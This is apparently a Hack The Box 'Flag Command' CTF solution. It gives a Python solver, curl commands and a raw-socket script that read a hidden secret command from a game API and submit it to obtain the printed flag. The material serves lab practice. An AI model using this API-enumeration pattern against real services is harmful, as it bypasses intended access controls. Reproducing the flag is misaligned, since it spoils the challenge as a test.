# HTB Flag Command :  Proof of Concept

## Working Exploit

### Complete Solver (`solve.py`)
```python
#!/usr/bin/env python3
"""
HTB Flag Command :  Automated Solver
Discovers the secret command via /api/options and submits it via /api/monitor.
"""

import requests

BASE_URL = "http://154.57.164.67:33172"

def solve(host: str = "154.57.164.67", port: int = 33172) -> str:
    base = f"http://{host}:{port}"
    
    # Step 1: Get all possible commands (including secret)
    options = requests.get(f"{base}/api/options", timeout=5).json()
    secret_cmd = options["allPossibleCommands"]["secret"][0]
    print(f"[*] Secret command: {secret_cmd}")
    
    # Step 2: Submit the secret command
    response = requests.post(
        f"{base}/api/monitor",
        json={"command": secret_cmd},
        timeout=5
    )
    
    # Step 3: Extract the flag
    message = response.json()["message"]
    print(f"[+] Response: {message}")
    return message

if __name__ == "__main__":
    import sys
    if len(sys.argv) == 3:
        solve(sys.argv[1], int(sys.argv[2]))
    else:
        solve()
```

### Usage
```bash
python3 solve.py
# Output: HTB{D3v3l0p3r_t00l5_4r3_b35t__t0015_wh4t_d0_y0u_Th1nk??}
```

---

## Manual Exploit with curl

### Step 1: Get Available Commands
```bash
curl http://154.57.164.67:33172/api/options
```

**Output:**
```json
{
  "allPossibleCommands": {
    "1": ["HEAD NORTH", "HEAD WEST", "HEAD EAST", "HEAD SOUTH"],
    "2": ["GO DEEPER INTO THE FOREST", "FOLLOW A MYSTERIOUS PATH", "CLIMB A TREE", "TURN BACK"],
    "3": ["EXPLORE A CAVE", "CROSS A RICKETY BRIDGE", "FOLLOW A GLOWING BUTTERFLY", "SET UP CAMP"],
    "4": ["ENTER A MAGICAL PORTAL", "SWIM ACROSS A MYSTERIOUS LAKE", "FOLLOW A SINGING SQUIRREL", "BUILD A RAFT AND SAIL DOWNSTREAM"],
    "secret": ["Blip-blop, in a pickle with a hiccup! Shmiggity-shmack"]
  }
}
```

### Step 2: Submit the Secret Command
```bash
curl -X POST http://154.57.164.67:33172/api/monitor \
  -H "Content-Type: application/json" \
  -d '{"command": "Blip-blop, in a pickle with a hiccup! Shmiggity-shmack"}'
```

**Output:**
```json
{"message": "HTB{D3v3l0p3r_t00l5_4r3_b35t__t0015_wh4t_d0_y0u_Th1nk??}"}
```

---

## Manual Exploit with Python (Raw Sockets)

```python
#!/usr/bin/env python3
import socket
import json
import time

HOST = "154.57.164.67"
PORT = 33172

def api_get(path):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(5)
    s.connect((HOST, PORT))
    s.sendall(f"GET {path} HTTP/1.1\r\nHost: {HOST}\r\n\r\n".encode())
    time.sleep(0.5)
    data = b""
    while b"\r\n\r\n" not in data:
        data += s.recv(1024)
    header_end = data.index(b"\r\n\r\n")
    body = data[header_end+4:]
    s.close()
    return json.loads(body)

def api_post(path, data):
    body = json.dumps(data)
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(5)
    s.connect((HOST, PORT))
    request = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"Content-Type: application/json\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"\r\n"
        f"{body}"
    )
    s.sendall(request.encode())
    time.sleep(0.5)
    resp = b""
    while b"\r\n\r\n" not in resp:
        resp += s.recv(1024)
    header_end = resp.index(b"\r\n\r\n")
    body = resp[header_end+4:]
    s.close()
    return json.loads(body)

# Get options
options = api_get("/api/options")
secret_cmd = options["allPossibleCommands"]["secret"][0]
print(f"Secret: {secret_cmd}")

# Submit secret command
result = api_post("/api/monitor", {"command": secret_cmd})
print(f"Flag: {result['message']}")
```

---

## API Response Analysis

### GET /api/options Response
| Key | Description |
|-----|-------------|
| `allPossibleCommands.1` | Step 1 commands (HEAD directions) |
| `allPossibleCommands.2` | Step 2 commands (forest exploration) |
| `allPossibleCommands.3` | Step 3 commands (cave/bridge/camp) |
| `allPossibleCommands.4` | Step 4 commands (portal/lake/squirrel/raft) |
| `allPossibleCommands.secret` | Hidden command that returns flag |

### POST /api/monitor Response
| Field | Description |
|-------|-------------|
| `message` | Game response or flag |

---

## Verification Checklist

- [ ] GET /api/options returns JSON with `allPossibleCommands`
- [ ] Response includes `secret` key with winning command
- [ ] POST /api/monitor with secret command returns flag in `message`
- [ ] Flag format: `HTB{...}`

---

## Key Technical Details

### Information Disclosure
The `/api/options` endpoint exposes the complete game state machine, including hidden "secret" commands not intended for normal play.

### Direct API Access
The frontend JavaScript references both endpoints, but typical players only interact via the UI. Directly querying the API bypasses the game flow entirely.

### Secret Command Logic
The secret command "Blip-blop, in a pickle with a hiccup! Shmiggity-shmack" is validated by the server and immediately returns the flag, bypassing all game steps.

---

## Flag
`HTB{D3v3l0p3r_t00l5_4r3_b35t__t0015_wh4t_d0_y0u_Th1nk??}`

---

## Dependencies
```bash
# For solve.py
pip install requests

# For raw socket version
# Standard library only (socket, json, time)
```

---

## Troubleshooting

| Issue | Solution |
|-------|----------|
| Connection refused | Start instance from HTB web UI first |
| "What are you trying to break??" | Command not in any option list :  check /api/options |
| Missing secret key | API may have been updated; re-fetch options |
| JSON parse error | Check Content-Type header is application/json |
| Timeout | Increase socket timeout or use requests library |
